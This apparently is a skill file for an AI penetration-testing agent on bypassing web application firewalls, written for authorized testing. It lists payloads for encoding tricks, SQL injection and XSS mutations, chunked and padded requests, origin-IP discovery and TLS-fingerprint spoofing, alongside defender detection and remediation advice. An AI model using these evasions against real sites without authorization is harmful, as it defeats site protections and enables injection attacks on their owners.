---
name: godmode-waf-bypass
description: "Web Application Firewall evasion for authorized testing: fingerprint the WAF (wafw00f), then bypass it via encoding/normalization gaps (URL/double-URL/unicode/overlong UTF-8), case and inline-comment mutation, keyword fragmentation, chunked transfer-encoding and HTTP/2 header/body-timing desync, JSON/XML/multipart parser discrepancies (WAFFLED), JSON-wrapped SQLi (Team82), request-size padding, TLS (JA3/JA4) fingerprint evasion, and origin-IP discovery to skip the WAF entirely. Includes per-WAF (Cloudflare/AWS/Akamai/Azure/F5/ModSecurity) fingerprints and tactics, and companion arsenal.md / bypasses.md. Load when a payload that should work is blocked (403/406/429/challenge), when confirming a WAF sits in front of the target, or when you need to tune SQLi/XSS/RCE payloads past a filter."
version: "1.1.0"
last_verified: "2026-12-25"
category: web
surface: "Web application behind a WAF / CDN"
severity: high
difficulty: advanced
triggers:
  - "waf bypass"
  - "bypass web application firewall"
  - "cloudflare bypass"
  - "modsecurity bypass"
  - "403 blocked payload"
  - "wafw00f"
  - "origin ip discovery"
  - "filter evasion"
tags:
  - waf-bypass
  - evasion
  - encoding
  - web
  - filter-evasion
mitre:
  - T1190
  - T1027
cwe:
  - CWE-693
  - CWE-436
owasp:
  - "A03:2021"
  - "WSTG-INPV-01"
capec:
  - CAPEC-120
tools:
  - wafw00f
  - burp-suite
  - nuclei
  - ffuf
  - sqlmap
prerequisites:
  - godmode-rules-of-engagement
related:
  - godmode-sqli
  - godmode-xss
  - godmode-parameter-pollution
  - godmode-request-smuggling
authorization: required
sources:
  - title: "OWASP WSTG — Testing for Reflected/Stored input & WAF evasion context (Input Validation Testing)"
    url: "https://owasp.org/www-project-web-security-testing-guide/latest/4-Web_Application_Security_Testing/07-Injection_Testing/"
    kind: standard
  - title: "Claroty Team82 — JSON-based SQL injection WAF bypass"
    url: "https://claroty.com/team82/research/js-on-security-off-abusing-json-based-sql-to-bypass-waf"
    date: "2022-12"
    kind: research
  - title: "WAFFLED: Exploiting Parsing Discrepancies to Bypass Web Application Firewalls (arXiv:2503.10846)"
    url: "https://arxiv.org/abs/2503.10846"
    date: "2025-03"
    kind: research
  - title: "Ethiack — Bypassing WAFs for fun and JS injection with parameter pollution"
    url: "https://blog.ethiack.com/blog/bypassing-wafs-for-fun-and-js-injection-with-parameter-pollution"
    date: "2025-09"
    kind: research
  - title: "Quarkslab — In WAF we (should not) trust"
    url: "https://blog.quarkslab.com/in-waf-we-should-not-trust.html"
    kind: research
  - title: "wafw00f — WAF fingerprinting tool"
    url: "https://github.com/EnableSecurity/wafw00f"
    kind: tool
  - title: "OWASP CRS — Core Rule Set (what you are bypassing)"
    url: "https://coreruleset.org/"
    kind: docs
  - title: "PayloadsAllTheThings — WAF bypass payloads"
    url: "https://github.com/swisskyrepo/PayloadsAllTheThings"
    kind: research
  - title: "The Register — Cloudflare fixes ACME-validation WAF bypass reaching origin servers"
    url: "https://www.theregister.com/2026/01/20/cloudflare_fixes_acme_validation/"
    date: "2026-01"
    kind: blog
  - title: "AWS — JA3/JA4 fingerprint + header-order rules in AWS WAF"
    url: "https://aws.amazon.com/blogs/security/"
    kind: docs
  - title: "Cloudflare — JA4 fingerprinting for threat detection"
    url: "https://blog.cloudflare.com/tag/waf/"
    kind: blog
  - title: "HackTricks — WAF bypass"
    url: "https://book.hacktricks.xyz/network-services-pentesting/pentesting-web/web-vulnerabilities-methodology"
    kind: research
---

# WAF Bypass / Filter Evasion — Offensive Testing Methodology

A WAF is a signature-and-heuristics layer between the client and the app. It is a speed bump, not a fix — and almost every bypass comes from the same root cause: **the WAF and the application parse the request differently.** Encode, mutate, fragment, or wrap your payload so the WAF sees something benign (or nothing) while the application still reconstructs the attack. The most durable bypasses in 2024–2025 are parser-discrepancy (JSON/multipart/XML), HTTP/2 body-timing, and just finding the origin IP and skipping the WAF entirely.

> **Authorization:** Evasion is only to validate that an *authorized* finding is reachable despite the WAF — never to attack out-of-scope systems. Report both the bypass and the underlying vuln. Origin-IP discovery can touch infrastructure the program may consider out of scope — confirm scope first. See `godmode-rules-of-engagement`.

## Quick Workflow

1. **Confirm & fingerprint the WAF** (wafw00f + manual tells). Know the vendor → know its blind spots.
2. **Characterize the block**: which bytes/keywords trip it? Binary-search the payload to find the exact trigger.
3. **Pick an evasion axis**: encoding → case/comment mutation → keyword fragmentation → protocol (chunked/HTTP2) → parser discrepancy (JSON/multipart) → padding.
4. **Reconstruct at the sink**: ensure the mutated payload still executes/parses in the target context.
5. **Or go around it**: find the origin IP and hit the app directly.
6. **Document the exact working mutation** and advise defense-in-depth (fix the vuln, don't rely on the WAF).

---

## Reconnaissance & Surface Mapping

```bash
# Fingerprint the WAF
wafw00f -a https://target.example/
# Manual tells: trigger a block and read the response
curl -s -o /dev/null -w '%{http_code}\n' "https://target.example/?x=<script>alert(1)</script>"
```

### Per-WAF fingerprints & known blind spots

| WAF | Fingerprint tells | Common blind spots to probe |
|---|---|---|
| **Cloudflare** | `Server: cloudflare`, `cf-ray`, `__cf_bm`, 1020/challenge page | origin IP exposure; JSON/multipart parsing; chunked body |
| **AWS WAF** | `x-amzn-*`, `x-amz-cf-id`; 403 w/ AWS request id | managed-rule gaps on parameter pollution / JSON; size limits |
| **Akamai** | `akamai`/`AkamaiGHost`, `x-akamai-*`, `ak_bmsc` | header-based rules; URL normalization |
| **Azure (Front Door/AppGW)** | `x-azure-ref`, DRS 2.x block pages | multipart/JSON parser diffs (WAFFLED) |
| **F5 BIG-IP ASM** | `TS`/`BIGipServer` cookies, support-id block page | encoding normalization; chunked TE |
| **Imperva** | `incap_ses`, `visid_incap`, `X-Iinfo` | parameter pollution; origin discovery |
| **ModSecurity / CRS** | generic 403, `Mod_Security`/`NOYB` strings | paranoia-level-dependent; comment/encoding mutations |

---

## Detection & Triage

```
# Find the exact trigger (binary search the payload)
Full payload blocked (403) ............ remove halves until it passes -> isolates the signature token
Only the keyword blocks ............... mutate the keyword (case/comment/fragment)
Only a byte blocks (< > ' ") .......... encode that byte (URL/unicode/entity)
Blocks in JSON POST but not GET ....... transport switch / parser discrepancy
Blocks small body, allows large ....... size-limit padding gap
Blocks via HTTP/1 only ................ try HTTP/2 (body-timing desync)
Blocks everywhere ..................... find origin IP, bypass the WAF entirely
```

Baseline each mutation against a known-blocked and a known-allowed request so you can attribute the result to your change, not to rate-limiting.

---

## Exploitation

### Encoding & normalization gaps

```text
# URL / double-URL encoding (WAF decodes once, app decodes twice, or vice versa)
%27%20OR%201=1            %2527 -> %27 -> '
# Unicode / overlong UTF-8 / full-width
%uff1cscript%uff1e        \u003c   ＜script＞
# HTML entities / mixed (for XSS contexts)
&#x3c;script&#x3e;        <scr%00ipt>
# Null byte / newline splitting
?x=<scr\x00ipt>           %0a / %0d to break signature contiguity
```

### Case & inline-comment mutation

```sql
UnIoN/**/SeLeCt         /*!50000UNION*/ SELECT        (MySQL versioned comment)
SELECT/*x*/pass FROM/*x*/users
```

### Keyword fragmentation (defeat naive one-pass stripping)

```sql
-- "SELSELECTECT" survives a filter that removes one "SELECT"
UNIOUNIONN SELSELECTECT 1
```

### Chunked transfer-encoding

Many WAFs inspect the decoded body poorly when it is chunked; split the payload across chunks so no single chunk matches a signature:

```http
POST /search HTTP/1.1
Host: target.example
Transfer-Encoding: chunked

3
q=U
4
NION
...
0

```

### HTTP/2 body-timing desync

In HTTP/2 the headers and body arrive separately, so some WAF deployments decide *before* the body is seen, or the proxy and backend parse the HTTP/2 → HTTP/1 downgrade differently. This forwards an uninspected body. See `godmode-request-smuggling` for the full desync mechanics; here it is a pure evasion primitive.

### JSON/XML/multipart parser discrepancies (WAFFLED, 2025)

The WAF and app disagree on how to parse structured bodies. Confirmed across AWS, Azure, Cloud Armor, Cloudflare, and ModSecurity (1,207 bypasses):

```json
// nested/odd JSON formatting the WAF mis-parses but the app accepts
{"a":{"b":"' OR 1=1-- -"}}
{"q":"UNION SELECT"/*comment the WAF JSON-parser chokes on*/}
```

```http
# multipart: duplicate Content-Disposition name / boundary edge cases
Content-Disposition: form-data; name="q"
Content-Disposition: form-data; name="q"   # one side reads the "clean" copy
```

### JSON-wrapped SQLi (Claroty Team82, 2022)

Wrap SQLi in JSON syntax/operators (`->`, `->>`, `@>`, `'{"a":"b"}'`) that the database parses but signature WAFs don't normalize — bypassed 5 major WAFs:

```sql
' OR JSON_EXTRACT('{"a":1}','$.a')=1-- -
' OR '{"x":"y"}'::jsonb ? 'x'-- -          -- PostgreSQL jsonb operator
```

### Request-size padding

Prepend large junk so the payload falls outside the WAF's inspected size window (each vendor has a default body-inspection limit — Quarkslab):

```text
{"junk":"AAAA...<tens of KB>...AAAA","q":"<payload after the limit>"}
```

### Parameter pollution split

Split the signature across duplicate params (ASP.NET comma-join, array stacks) — full technique in `godmode-parameter-pollution`.

### Go around it — origin-IP discovery

If you reach the origin directly, the WAF is irrelevant. Non-destructive discovery:

```bash
# Historical DNS / certificate transparency / passive sources
# - crt.sh, SecurityTrails, Censys/Shodan for the real IP behind the CDN
# - old DNS records, mail (MX) records, dev/staging subdomains not on the CDN
# - SSRF/verbose errors leaking the internal address
curl -s --resolve target.example:443:<origin-ip> https://target.example/   # test direct hit
# tools: unwaf, cloudflair-style IP hunting (authorized scope only)
```

### TLS fingerprint (JA3/JA4) evasion

Modern WAFs (AWS WAF, Cloudflare) increasingly gate on the TLS **ClientHello** fingerprint (JA3/JA4 — a hash of cipher order, extensions, ALPN, curves) and HTTP header order, not just the payload. A scripted client (`requests`, stock `curl`) has a tell-tale fingerprint that the WAF flags before it even reads your request.

```bash
# Present a browser-shaped ClientHello so JA3/JA4 matches a real browser.
curl_chrome116 https://target.example/           # curl-impersonate (chrome/firefox builds)
# or use a TLS-mimicking HTTP client: utls (Go), tls-client, hrequests (Python)
```

Note this is **anti-bot evasion**, not payload evasion — it gets your traffic *treated as a browser* so your payload-level bypasses aren't pre-filtered. Layered defenses (IP-rate + JA4-rate + managed bot rules) still catch spoofing; combine with legitimate-looking header order and timing.

---

## Payload Arsenal

The technique catalogue below is the curated path; the **exhaustive cross-surface arsenal** (per-byte encodings, per-context SQLi/XSS/RCE/path-traversal mutation sets, protocol-layer tricks, and the matching sqlmap tamper chains) is in [`arsenal.md`](arsenal.md). Always confirm the mutated payload still executes at the sink.

### Encoding ladder (try in order; WAF/app decode-depth mismatch is the gap)

```text
plain      '  <  >  "  ;  (  )  SELECT
URL        %27 %3c %3e %22 %3b           double-URL %2527 -> %27 (proxy decodes twice)
unicode    \u003c  %uff1c  ＜ (full-width)  overlong %c0%bc
HTML ent.  &#x3c; &#60; &lt;  (HTML/attribute sinks)
mixed/null <scr%00ipt>  %0a %0d %09 to break signature contiguity
hex/char   0x61646d696e  CHAR(97,100)  CHR(97)||CHR(100)
base64     where the app base64-decodes a param before using it
```

### Keyword / token mutation (defeat signature on a keyword)

```sql
UnIoN SeLeCt            -- case
UN/**/ION SE/**/LECT    -- inline comment
/*!50000UNION*/ SELECT  -- MySQL versioned comment
UNIOUNIONN SELSELECTECT -- survive one-pass keyword stripping
'OR(1)=(1)'  'OR+1=1'   -- whitespace alternatives: /**/ + %0a %0b %0c %a0 ( )
```

### Structured-body parser discrepancy (WAFFLED, 2025 — the highest-yield modern class)

```json
{"a":{"b":"' OR 1=1-- -"}}                         // nesting the WAF mis-parses
{"q":"UNION SELECT"/*comment WAF's JSON parser chokes on*/}
```
```http
Content-Disposition: form-data; name="q"
Content-Disposition: form-data; name="q"           # duplicate — tiers read different copies
```

### JSON-wrapped SQLi (Team82, 2022 — still bypasses signature WAFs)

```sql
' OR JSON_EXTRACT('{"a":1}','$.a')=1-- -
' OR '{"x":"y"}'::jsonb ? 'x'-- -                   -- PostgreSQL jsonb operator
```

### Protocol / size (get the bytes past inspection, not the parser)

```text
chunked TE : split the signature across tiny chunks (3\r\nq=U 4\r\nNION ...)
HTTP/2     : header/body-timing desync; WAF decides before body (godmode-request-smuggling)
padding    : {"junk":"A"*<tens of KB>, "q":"<payload past the inspection window>"}
HPP        : ?q=UNI&q=ON SELECT  (ASP.NET comma-join; godmode-parameter-pollution)
```

---

## Current Techniques & Recent CVEs

| Date | Technique / research | Applies to | Notes / Source |
|---|---|---|---|
| 2026-01 | **Cloudflare ACME-challenge WAF bypass** — requests to `/.well-known/acme-challenge/` skipped WAF checks and reached the origin; a path-exemption gap, not a payload trick | Cloudflare edge (patched Jan 2026) | The Register / Security Affairs — exempted paths are a recurring WAF blind spot to probe |
| 2025 | **TLS JA3/JA4 fingerprint gating + evasion** — AWS WAF (JA4 rate rules, early 2025) and Cloudflare fingerprint the ClientHello/header-order; scripted clients are flagged pre-payload, so bypass needs a browser-shaped TLS stack (curl-impersonate/utls) | AWS WAF, Cloudflare, bot-management layers | layered IP+JA4+bot rules still catch naive spoofing |
| 2025-09 | **Parameter-pollution payload splitting** (ASP.NET comma-join) | ASP.NET behind WAFs | ~17.6% → ~70.6% bypass (Ethiack) |
| 2025-03 | **Parser-discrepancy bypasses** (JSON/multipart/XML) | AWS, Azure, Cloud Armor, Cloudflare, ModSecurity | 1,207 confirmed; fix = RFC-strict normalization (WAFFLED) |
| ongoing | **HTTP/2 header/body-timing desync evasion** | proxies that downgrade HTTP/2 | WAF decides before body; see `godmode-request-smuggling` |
| 2022-12 | **JSON-wrapped SQLi** | DBs supporting JSON operators behind signature WAFs | bypassed 5 major WAFs (Claroty Team82) |
| ongoing | **Request-size padding** | WAFs with a body-inspection size cap | Quarkslab |

WAF bypass is a technique class, not a CVE. Verify any product-specific bypass CVE against the vendor advisory.

## WAF / Filter / Defense Bypass

This skill *is* the bypass reference; the sections above are the technique catalogue and [`bypasses.md`](bypasses.md) is the exhaustive cross-surface playbook (every evasion axis tied to the defense it defeats and the observable it leaves, plus per-WAF tactics). Layering is key: fingerprint → isolate trigger → smallest effective mutation → verify at sink. Combine encoding + fragmentation + transport for hardened WAFs, and keep `godmode-parameter-pollution` and `godmode-request-smuggling` in reach for the discrepancy-based bypasses.

## Proving Impact (Safe PoC)

- The deliverable is **the working request plus the underlying vuln** — show the clean payload blocked (403) and the mutated payload succeeding with a benign marker (`alert(document.domain)`, `version()`), side by side.
- For origin-IP bypass, demonstrate a single authorized request reaching the origin directly; do not scan or attack the origin beyond the proof.
- Never use the bypass to run a destructive payload — the bypass is the finding, not the damage.
- Record the exact mutation so the WAF rule can be fixed and so the app fix can be verified independently.

## Detection / Defender View

- **In logs:** bursts of near-identical requests with incremental encoding/casing changes (payload tuning); chunked bodies with tiny chunks; HTTP/2 requests with unusual framing; oversized bodies with a small suspicious tail; duplicate parameters/keys; direct hits to the origin IP bypassing the CDN.
- **Telemetry/queries:** alert on requests that reach the origin without the CDN's shared-secret header; on decode-depth anomalies; on JSON/multipart that the app parses differently than the WAF logged; on 403→200 flips for the same logical payload.
- **Hunt:** origin exposed via CT logs / old DNS; traffic to the origin not sourced from CDN ranges; WAF block-rate suddenly dropping for a client while the app sees attack traffic.

## Remediation

- **Fix the vulnerability** — the WAF is defense-in-depth, never the control. A bypassable WAF over a real bug is a real bug.
- **Normalize before inspection (RFC-strict):** decode consistently, reject ambiguous/duplicate parameters and JSON keys, and make the WAF and app share the same parser/canonicalization (WAFFLED's HTTP-Normalizer approach).
- **Lock the origin to the CDN/WAF:** allowlist CDN source IPs at the origin firewall and require a secret header the CDN injects, so direct-to-origin requests are refused. Rotate and don't leak the origin IP (CT, DNS history, SSRF).
- **Inspect the full body** regardless of size/encoding/chunking; cap and reject oversized/over-nested bodies.
- **Tune rules to the app** (positive-security/allowlist where feasible) rather than relying on generic signatures; keep CRS paranoia level appropriate.

## Engagement Cheatsheet

```bash
# 1. fingerprint
wafw00f -a https://target.example/
# 2. isolate the trigger (binary-search the blocked payload)
# 3. mutate: encode -> case/comment -> fragment -> chunked/HTTP2 -> JSON/multipart discrepancy -> padding
# 4. verify at sink (payload still executes): benign marker only
# 5. or find origin IP (crt.sh/Censys/old DNS) and curl --resolve direct
# 6. report BOTH the bypass and the underlying vuln; "lock origin to CDN + fix the bug"
```

## Pitfalls & OPSEC

- A mutation that passes the WAF but **doesn't execute at the sink is useless** — always confirm context (HTML/JS/SQL/attribute).
- **Rate-limiting/bans:** tuning payloads trips rate limits and can block your IP — throttle, rotate where authorized, and baseline carefully.
- Origin-IP discovery can stray **out of scope** or hit shared infrastructure — confirm scope before direct-to-origin testing.
- WAFs update; a public bypass may be patched — re-derive against the live target, don't trust stale payload lists.
- Don't conclude "no WAF" from one 200 — some WAFs only inspect certain methods/paths or operate in monitor mode.
- Challenge pages (JS/CAPTCHA) aren't signature blocks — they need a different approach (headless browser) and are often a sign you're near a bot-management layer, not a payload filter.

## Key References

- CWE-693 (protection mechanism failure), CWE-436 (interpretation conflict); OWASP A03:2021; WSTG Input Validation Testing; CAPEC-120; ATT&CK T1190, T1027.
- OWASP WSTG — Injection / Input Validation Testing — https://owasp.org/www-project-web-security-testing-guide/
- Claroty Team82 — JSON-based SQLi WAF bypass (2022) — https://claroty.com/team82/research/js-on-security-off-abusing-json-based-sql-to-bypass-waf
- WAFFLED — parsing-discrepancy WAF bypasses (arXiv:2503.10846, 2025) — https://arxiv.org/abs/2503.10846
- Ethiack — parameter-pollution WAF bypass (2025) — https://blog.ethiack.com/blog/bypassing-wafs-for-fun-and-js-injection-with-parameter-pollution
- Quarkslab — In WAF we (should not) trust — https://blog.quarkslab.com/in-waf-we-should-not-trust.html
- wafw00f — https://github.com/EnableSecurity/wafw00f · OWASP CRS — https://coreruleset.org/ · PayloadsAllTheThings — https://github.com/swisskyrepo/PayloadsAllTheThings
